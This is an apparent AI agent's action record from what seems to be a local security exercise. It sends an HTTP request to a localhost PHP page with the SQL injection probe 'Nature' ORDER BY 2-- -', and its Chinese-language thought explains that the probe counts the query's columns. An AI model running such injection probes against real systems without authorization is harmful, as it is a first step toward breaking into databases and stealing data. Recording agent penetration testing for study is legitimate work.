# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试ORDER BY 1和2确认列数下界

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, ORDER BY 1应成功，若ORDER BY 2报错则列数=1","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' ORDER BY 2-- -","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"测试ORDER BY 1和2确认列数下界","identifier":"sqli_order_by_1_2_test","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

